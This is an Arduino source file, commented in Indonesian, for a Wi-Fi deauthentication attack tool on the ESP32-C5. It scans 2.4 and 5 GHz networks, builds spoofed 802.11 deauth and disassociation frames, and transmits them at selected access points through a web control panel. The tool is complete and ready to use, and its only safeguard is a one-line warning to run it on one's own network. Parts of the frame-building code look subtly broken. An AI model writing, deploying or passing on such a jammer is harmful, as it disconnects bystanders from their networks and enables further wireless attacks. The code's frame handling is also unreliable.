/*
 * deauther_esp32c5.ino
 * Deauther Dual-Band (2.4 GHz + 5 GHz) untuk ESP32-C5
 *
 * Fitur:
 *  - Scan jaringan 2.4/5 GHz, pilih target berdasarkan BSSID + channel
 *  - Deauth broadcast & targeted (deauth/disassoc) via esp_wifi raw 802.11 TX
 *  - Mode deauth (satu channel) + band hop (2.4G, 5G, atau keduanya)
 *  - Kontrol via Web UI (WiFi AP lokal + captive portal ringan) / Serial
 *  - Statistik: total frame terkirim, durasi, target aktif
 *
 * Board  : ESP32-C5 Dev Module (arduino-esp32 core 3.x)
 * Flash  : lihat PENJELASAN di akhir file / pesan chat
 *
 * PERINGATAN: Hanya gunakan pada jaringan milikmu sendiri / lab terisolasi.
 */

#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_netif.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <esp_random.h>
#include <SPIFFS.h>

// ===================== Konfigurasi =====================
static const char* AP_SSID = "Deauther-C5";
static const char* AP_PASS = "deauther123";   // >= 8 char, atau "" untuk open
static const uint16_t SERVER_PORT = 80;

#define DEAUTH_REASON 7
#define MAX_TARGETS 64

// ===================== State =====================
struct Target {
  uint8_t  bssid[6];
  char     ssid[33];
  uint8_t  channel;
  int8_t   rssi;
  bool     selected;
};

static Target targets[MAX_TARGETS];
static int    targetCount = 0;

static volatile bool     attackRunning = false;
static volatile bool     attackPaused  = false;
static volatile uint8_t  attackMode    = 0;  // 0=deauth, 1=disassoc, 2=both
static volatile uint8_t  hopMode       = 0;  // 0=off, 1=24G, 2=5G, 3=dual
static volatile uint32_t frameCount    = 0;
static volatile uint32_t startMs       = 0;
static uint32_t lastHopMs              = 0;
static uint8_t  curChannel             = 1;

WebServer  server(SERVER_PORT);
DNSServer  dnsServer;

// ===================== Helpers =====================
static void bssidToStr(const uint8_t* b, char* out, size_t n) {
  snprintf(out, n, "%02X:%02X:%02X:%02X:%02X:%02X", b[0], b[1], b[2], b[3], b[4], b[5]);
}

static bool parseBssid(const String& s, uint8_t out[6]) {
  unsigned int v[6];
  if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)v[i];
  return true;
}

static void* allocFrame(uint8_t** payload, size_t bodyLen) {
  // 802.11 management frame: 24 byte header + body
  uint8_t* buf = (uint8_t*)calloc(1, 24 + bodyLen);
  if (!buf) return nullptr;
  *payload = buf + 24;
  return buf;
}

static void buildDeauth(uint8_t* frame, const uint8_t src[6], const uint8_t dst[6], const uint8_t bssid[6], uint16_t reason) {
  memset(frame, 0, 26);
  // Frame control: management, deauth (type=0 subtype=12) => 0xC0
  frame[0] = 0xC0; frame[1] = 0x00;
  frame[4] = 0xFF; frame[5] = 0xFF; frame[6] = 0xFF; frame[7] = 0xFF; frame[8] = 0xFF; frame[9] = 0xFF; // addr1 broadcast
  memcpy(frame + 10, src, 6);    // addr2 = AP / spoofed source
  memcpy(frame + 16, bssid, 6);  // addr3 = BSSID
  frame[24] = reason & 0xFF;
  frame[25] = (reason >> 8) & 0xFF;
}

static void buildDisassoc(uint8_t* frame, const uint8_t src[6], const uint8_t dst[6], const uint8_t bssid[6], uint16_t reason) {
  memset(frame, 0, 26);
  frame[0] = 0xA0; frame[1] = 0x00; // disassoc
  memcpy(frame + 4, dst, 6);
  memcpy(frame + 10, src, 6);
  memcpy(frame + 16, bssid, 6);
  frame[24] = reason & 0xFF;
  frame[25] = (reason >> 8) & 0xFF;
}

static bool sendRawFrame(const uint8_t* frame, size_t len) {
  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, len, false);
  if (err != ESP_OK) {
    // fallback: coba interface STA
    err = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
  }
  return err == ESP_OK;
}

// ===================== Scan =====================
static void doScan() {
  if (attackRunning) return;
  WiFi.scanDelete();
  int n = WiFi.scanNetworks(false, true);
  targetCount = 0;
  for (int i = 0; i < n && targetCount < MAX_TARGETS; i++) {
    Target& t = targets[targetCount];
    String s = WiFi.SSID(i);
    if (s.length() == 0) s = "<hidden>";
    snprintf(t.ssid, sizeof(t.ssid), "%s", s.c_str());
    const uint8_t* b = WiFi.BSSID(i);
    if (b) memcpy(t.bssid, b, 6); else memset(t.bssid, 0, 6);
    t.channel = (uint8_t)WiFi.channel(i);
    t.rssi    = WiFi.RSSI(i);
    t.selected = false;
    targetCount++;
  }
  WiFi.scanDelete();
}

// ===================== Attack loop =====================
static void startAttack() {
  if (targetCount == 0) doScan();
  if (attackMode > 2) attackMode = 2;
  attackRunning = true;
  attackPaused  = false;
  frameCount = 0;
  startMs = millis();
  lastHopMs = millis();
}

static void stopAttack() {
  attackRunning = false;
  attackPaused  = false;
}

static void channelHop() {
  if (hopMode == 0) return;
  uint32_t now = millis();
  if (now - lastHopMs < 150) return;
  lastHopMs = now;

  if (hopMode == 1) { // 2.4 GHz 1..13
    curChannel = (curChannel >= 13 || curChannel < 1) ? 1 : curChannel + 1;
  } else if (hopMode == 2) { // 5 GHz 36..165 step 4
    if (curChannel < 36 || curChannel >= 165) curChannel = 36;
    else curChannel += 4;
  } else { // dual: sweep 1..13 lalu 36..165
    if (curChannel < 13) curChannel++;
    else if (curChannel < 36) curChannel = 36;
    else if (curChannel < 165) curChannel += 4;
    else curChannel = 1;
  }
  esp_wifi_set_channel(curChannel, WIFI_SECOND_CHAN_NONE);
}

static void attackTick() {
  if (!attackRunning || attackPaused) return;
  channelHop();

  if (targetCount == 0) { stopAttack(); return; }

  uint8_t frameBuf[64];
  uint8_t* frame = frameBuf;
  // addr1 broadcast untuk deauth; disassoc perlu unicast, tapi kita kirim keduanya
  // pada channel target yang relevan
  for (int i = 0; i < targetCount; i++) {
    Target& t = targets[i];
    if (!t.selected) continue;
    // set channel target (jika hop off)
    if (hopMode == 0) {
      esp_wifi_set_channel(t.channel, WIFI_SECOND_CHAN_NONE);
    }
    if (attackMode == 0 || attackMode == 2) {
      buildDeauth(frame, t.bssid, nullptr, t.bssid, DEAUTH_REASON);
      frame[4]=0xFF; frame[5]=0xFF; frame[6]=0xFF; frame[7]=0xFF; frame[8]=0xFF; frame[9]=0xFF;
      if (sendRawFrame(frame, 26)) frameCount++;
    }
    if (attackMode == 1 || attackMode == 2) {
      buildDisassoc(frame, t.bssid, t.bssid, t.bssid, DEAUTH_REASON);
      if (sendRawFrame(frame, 26)) frameCount++;
    }
  }
  delay(5);
}

// ===================== Web UI =====================
static const char* HTML_HEAD = R"HTML(<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Deauther ESP32-C5</title>
<style>
:root{--bg:#0d1117;--card:#161b22;--line:#30363d;--txt:#c9d1d9;--dim:#8b949e;--acc:#22d3ee;--ok:#3fb950;--bad:#f85149;--warn:#d29922}
*{box-sizing:border-box;margin:0;padding:0}
body{background:var(--bg);color:var(--txt);font-family:system-ui,-apple-system,Segoe UI,Roboto,sans-serif;padding:16px;max-width:900px;margin:0 auto}
h1{font-size:1.2rem;color:var(--acc);margin-bottom:4px}
.sub{color:var(--dim);font-size:.75rem;margin-bottom:16px}
.card{background:var(--card);border:1px solid var(--line);border-radius:10px;padding:14px;margin-bottom:12px}
.row{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
button{background:var(--acc);color:#000;border:0;border-radius:8px;padding:9px 16px;font-weight:700;cursor:pointer;font-size:.85rem}
button.sec{background:#30363d;color:var(--txt)}
button.bad{background:var(--bad);color:#fff}
button:disabled{opacity:.4;cursor:not-allowed}
select,input[type=text]{background:#0d1117;color:var(--txt);border:1px solid var(--line);border-radius:8px;padding:8px 10px;font-size:.85rem}
label{font-size:.8rem;color:var(--dim)}
.stit{display:flex;justify-content:space-between;align-items:center;margin-bottom:10px}
.badge{background:#30363d;color:var(--acc);border-radius:20px;padding:2px 10px;font-size:.75rem;font-weight:700}
table{width:100%;border-collapse:collapse;font-size:.8rem}
th,td{text-align:left;padding:7px 6px;border-bottom:1px solid var(--line)}
th{color:var(--dim);font-weight:600;font-size:.72rem;text-transform:uppercase;letter-spacing:.04em}
tr:hover{background:#1c2128}
.chip{display:inline-block;background:#30363d;border-radius:6px;padding:1px 6px;font-size:.7rem}
.chip.g{background:#1f6f3f;color:#a7f3c0}.chip.y{background:#6f5a1f;color:#ffe9a7}
.stat{display:grid;grid-template-columns:repeat(auto-fit,minmax(130px,1fr));gap:8px}
.stat div{background:#0d1117;border:1px solid var(--line);border-radius:8px;padding:10px;text-align:center}
.stat b{display:block;font-size:1.3rem;color:var(--acc);margin-bottom:2px}
.stat span{font-size:.7rem;color:var(--dim)}
.hidden{display:none}
.sel{width:18px;height:18px;accent-color:var(--acc);cursor:pointer}
.toast{position:fixed;bottom:16px;left:50%;transform:translateX(-50%);background:var(--ok);color:#000;padding:8px 18px;border-radius:8px;font-weight:700;font-size:.82rem;opacity:0;transition:opacity .3s;pointer-events:none}
.toast.show{opacity:1}
footer{color:var(--dim);font-size:.7rem;text-align:center;margin-top:14px}
</style></head><body>)HTML";

static const char* HTML_BODY = R"HTML(
<h1>Deauther ESP32-C5</h1>
<div class="sub">Dual-band 2.4 GHz + 5 GHz &middot; <span id="stateTxt">IDLE</span></div>

<div class="card">
  <div class="row" style="justify-content:space-between">
    <div><div style="font-size:.78rem;color:var(--dim)">Status</div><div style="font-weight:700" id="stat">Idle</div></div>
    <div class="row">
      <button class="sec" onclick="scan()" id="btnScan">Scan Jaringan</button>
      <button onclick="start()" id="btnStart">Jalankan</button>
      <button class="bad" onclick="stop()" id="btnStop" disabled>Hentikan</button>
    </div>
  </div>
</div>

<div class="card">
  <div class="row">
    <label>Mode</label>
    <select id="mode">
      <option value="0">Deauth</option>
      <option value="1">Disassoc</option>
      <option value="2">Deauth + Disassoc</option>
    </select>
    <label>Hop Band</label>
    <select id="hop">
      <option value="0">Off (channel target)</option>
      <option value="1">2.4 GHz</option>
      <option value="2">5 GHz</option>
      <option value="3">Dual-band</option>
    </select>
  </div>
</div>

<div class="card">
  <div class="stat">
    <div><b id="sFrames">0</b><span>Frame Terkirim</span></div>
    <div><b id="sTargets">0</b><span>Target Dipilih</span></div>
    <div><b id="sTime">0s</b><span>Durasi</span></div>
    <div><b id="sCh">-</b><span>Channel</span></div>
  </div>
</div>

<div class="card">
  <div class="stit"><span style="font-weight:700">Daftar Jaringan <span class="badge" id="netCount">0</span></span>
  <button class="sec" onclick="selectAll()" style="padding:5px 10px;font-size:.75rem">Pilih Semua</button></div>
  <div style="overflow-x:auto"><table>
    <thead><tr><th></th><th>SSID</th><th>Band</th><th>Ch</th><th>RSSI</th><th>BSSID</th></tr></thead>
    <tbody id="tbody"></tbody>
  </table></div>
</div>

<footer>ESP32-C5 &middot; gunakan hanya untuk jaringan milik sendiri / lab</footer>
<div class="toast" id="toast"></div>

<script>
let targets=[],selected=new Set();
const $=id=>document.getElementById(id);
function toast(m){const t=$('toast');t.textContent=m;t.classList.add('show');setTimeout(()=>t.classList.remove('show'),1800)}
function band(ch){return ch>14?'5G':'2.4G'}
async function scan(){
  const b=$('btnScan');b.disabled=true;b.textContent='Scanning...';
  try{
    const r=await fetch('/api/scan',{method:'POST'});const d=await r.json();
    targets=d.targets||[];$('netCount').textContent=targets.length;
    render();toast('Scan selesai: '+targets.length+' jaringan');
  }catch(e){toast('Scan gagal')}
  b.disabled=false;b.textContent='Scan Jaringan';
}
function render(){
  const tb=$('tbody');tb.innerHTML='';
  targets.forEach((t,i)=>{
    const tr=document.createElement('tr');
    tr.innerHTML=`<td><input type="checkbox" class="sel" ${selected.has(i)?'checked':''} onchange="toggle(${i},this.checked)"></td>
    <td>${t.ssid}</td><td><span class="chip ${t.channel>14?'y':'g'}">${band(t.channel)}</span></td>
    <td>${t.channel}</td><td>${t.rssi} dBm</td><td><span class="chip">${t.bssid}</span></td>`;
    tb.appendChild(tr);
  });
  $('sTargets').textContent=selected.size;
}
function toggle(i,v){v?selected.add(i):selected.delete(i);$('sTargets').textContent=selected.size}
function selectAll(){if(selected.size===targets.length)selected.clear();else targets.forEach((_,i)=>selected.add(i));render()}
function selectedList(){return Array.from(selected).map(i=>targets[i])}
async function start(){
  if(!targets.length){toast('Scan dulu');return}
  if(!selected.size){toast('Pilih minimal 1 target');return}
  const body={mode:parseInt($('mode').value),hop:parseInt($('hop').value),targets:selectedList()};
  const r=await fetch('/api/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)});
  if(r.ok){$('btnStart').disabled=true;$('btnStop').disabled=false;toast('Serangan dimulai')}
}
async function stop(){
  await fetch('/api/stop',{method:'POST'});
  $('btnStart').disabled=false;$('btnStop').disabled=true;toast('Dihentikan');
}
async function poll(){
  try{
    const r=await fetch('/api/status');const d=await r.json();
    $('sFrames').textContent=d.frames;$('sTargets').textContent=selected.size;
    $('sTime').textContent=d.elapsed+'s';$('sCh').textContent=d.channel||'-';
    $('stat').textContent=d.running?'Berjalan':'Idle';
    $('stateTxt').textContent=d.running?'AKTIF':'IDLE';
    $('stateTxt').style.color=d.running?'var(--ok)':'var(--dim)';
  }catch(e){}
}
setInterval(poll,1000);poll();
</script></body></html>)HTML";

// ===================== HTTP handlers =====================
static void handleRoot() {
  server.sendHeader("Cache-Control", "no-store");
  server.send(200, "text/html", String(HTML_HEAD) + HTML_BODY);
}

static void handleScanApi() {
  doScan();
  String json = "{\"targets\":[";
  for (int i = 0; i < targetCount; i++) {
    if (i) json += ",";
    char mac[18]; bssidToStr(targets[i].bssid, mac, sizeof(mac));
    json += "{\"ssid\":\"";
    // escape
    for (size_t k = 0; k < strlen(targets[i].ssid); k++) {
      char c = targets[i].ssid[k];
      if (c == '"' || c == '\\') { json += '\\'; json += c; }
      else if (c >= 32) json += c;
    }
    json += "\",\"bssid\":\""; json += mac;
    json += "\",\"channel\":"; json += String(targets[i].channel);
    json += ",\"rssi\":"; json += String(targets[i].rssi);
    json += "}";
  }
  json += "]}";
  server.send(200, "application/json", json);
}

static void handleStatusApi() {
  uint32_t elapsed = attackRunning ? (millis() - startMs) / 1000 : 0;
  String json = "{\"running\":"; json += attackRunning ? "true" : "false";
  json += ",\"frames\":"; json += String((uint32_t)frameCount);
  json += ",\"elapsed\":"; json += String((unsigned long)elapsed);
  json += ",\"channel\":"; json += String((unsigned)curChannel);
  json += "}";
  server.send(200, "application/json", json);
}

static void handleStartApi() {
  if (server.hasArg("plain")) {
    String body = server.arg("plain");
    // parse minimal (tanpa library JSON): ambil mode, hop, targets
    int m = body.indexOf("\"mode\":"); if (m >= 0) attackMode = (uint8_t)body.substring(m + 7).toInt();
    int h = body.indexOf("\"hop\":");   if (h >= 0) hopMode    = (uint8_t)body.substring(h + 6).toInt();
    int t = body.indexOf("\"targets\":");
    if (t >= 0) {
      // reset pilihan
      for (int i = 0; i < targetCount; i++) targets[i].selected = false;
      // cari objek target di dalam array [{...},{...}]
      int p = body.indexOf('[', t);
      int end = body.lastIndexOf(']');
      while (p >= 0 && p < end) {
        int ob = body.indexOf('{', p);
        if (ob < 0 || ob > end) break;
        int cb = body.indexOf('}', ob);
        if (cb < 0) break;
        String obj = body.substring(ob, cb + 1);
        int bi = obj.indexOf("\"bssid\":");
        if (bi >= 0) {
          String bs = obj.substring(bi + 8);
          bs.trim();
          // ambil nilai string
          int q1 = bs.indexOf('"'); int q2 = bs.indexOf('"', q1 + 1);
          if (q1 >= 0 && q2 > q1) {
            uint8_t mac[6];
            if (parseBssid(bs.substring(q1 + 1, q2), mac)) {
              for (int i = 0; i < targetCount; i++) {
                if (memcmp(targets[i].bssid, mac, 6) == 0) { targets[i].selected = true; break; }
              }
            }
          }
        }
        p = cb + 1;
      }
    }
  }
  startAttack();
  server.send(200, "application/json", "{\"ok\":true}");
}

static void handleStopApi() {
  stopAttack();
  server.send(200, "application/json", "{\"ok\":true}");
}

// ===================== Setup =====================
void setup() {
  Serial.begin(115200);
  delay(300);
  Serial.println(F("\n=== Deauther ESP32-C5 ==="));

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS);
  Serial.print(F("AP: ")); Serial.println(AP_SSID);
  Serial.print(F("IP: ")); Serial.println(WiFi.softAPIP());

  dnsServer.start(53, "*", WiFi.softAPIP());

  // konfigurasi radio
  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

  server.on("/", HTTP_GET, handleRoot);
  server.on("/api/scan", HTTP_POST, handleScanApi);
  server.on("/api/status", HTTP_GET, handleStatusApi);
  server.on("/api/start", HTTP_POST, handleStartApi);
  server.on("/api/stop", HTTP_POST, handleStopApi);
  server.begin();
  Serial.println(F("Web server siap di http://192.168.4.1"));
}

void loop() {
  dnsServer.processNextRequest();
  server.handleClient();
  attackTick();
}
